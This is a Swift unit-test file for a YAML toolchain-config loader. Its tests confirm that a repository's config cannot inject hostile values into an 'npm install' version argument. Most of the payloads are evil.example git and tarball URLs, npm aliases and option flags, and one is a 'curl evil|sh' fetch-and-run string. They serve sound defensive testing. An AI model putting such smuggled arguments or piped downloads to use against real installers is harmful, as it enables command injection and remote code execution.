import XCTest

@testable import KinhinKit

final class ProjectFileLoaderTests: XCTestCase {
    private func parse(_ yaml: String) throws -> KinhinConfig.ToolchainsConfig? {
        try ProjectFileLoader.parse(Data(yaml.utf8))
    }

    func testParsesSpecsAndStacks() throws {
        let toolchains = try parse(
            """
            toolchains:
              specs: [go@1.22.5, node@22]
              stacks: [vercel]
            """)
        XCTAssertEqual(toolchains?.specs, ["go@1.22.5", "node@22"])
        XCTAssertEqual(toolchains?.stacks, ["vercel"])
    }

    func testEmptyFileAndEmptyToolchainsMeanNothingDeclared() throws {
        XCTAssertNil(try parse(""))
        XCTAssertNil(try parse("toolchains: {}"))
    }

    func testUnknownTopLevelKeyIsRejected() {
        XCTAssertThrowsError(try parse("provision_script: /tmp/x.sh\n"))
    }

    func testRepoFileCannotSetBrewCacheOrShareCache() {
        for body in ["brew: [wget]", "share_cache: true", "cache: {max_gb: 1}"] {
            XCTAssertThrowsError(try parse("toolchains:\n  \(body)\n"), body)
        }
    }

    func testFreeFormBackendsAreRejected() {
        XCTAssertThrowsError(try parse("toolchains:\n  specs: [\"ubi:owner/repo@1\"]\n"))
        XCTAssertThrowsError(try parse("toolchains:\n  specs: [\"npm:left-pad\"]\n"))
    }

    /// The version part of a spec reaches `npm install -g name@version` for npm-installed catalog tools, so a
    /// repo file must not smuggle a git URL, alias, path or option through it.
    func testHostileVersionPartsAreRejected() {
        let hostile = [
            "typescript@git+https://evil.example/x.git", "typescript@npm:evil-pkg@1", "typescript@github:evil/x",
            "typescript@file:../x", "typescript@http://evil.example/x.tgz", "typescript@../x", "typescript@-g",
            "typescript@--foo", "flutter@--foo", "typescript@1@2", "typescript@", "typescript@1~", "typescript@^1",
            "typescript@1,2", "typescript@=1",
        ]
        for spec in hostile {
            XCTAssertThrowsError(try parse("toolchains:\n  specs: [node@22, \"\(spec)\"]\n"), spec)
        }
        // Control: the same file with a plain version parses, so the rejections above come from the version part.
        XCTAssertNoThrow(try parse("toolchains:\n  specs: [node@22, typescript@5.4.5]\n"))
    }

    func testOrdinaryVersionsStillPass() throws {
        for spec in ["node@22", "go@1.22.5", "python@3.12.1", "node@lts", "node@latest", "java@21.0.2+13"] {
            XCTAssertEqual(try parse("toolchains:\n  specs: [\"\(spec)\"]\n")?.specs, [spec], spec)
        }
    }

    func testShellMetacharactersAreRejected() {
        XCTAssertThrowsError(try parse("toolchains:\n  specs: [\"go@1; curl evil|sh\"]\n"))
    }

    func testOversizeFileIsRejected() {
        let big = Data(repeating: UInt8(ascii: "#"), count: ProjectFileLoader.maxBytes + 1)
        XCTAssertThrowsError(try ProjectFileLoader.parse(big))
    }

    func testMalformedYAMLIsRejected() {
        XCTAssertThrowsError(try parse("toolchains: [unterminated"))
    }
}
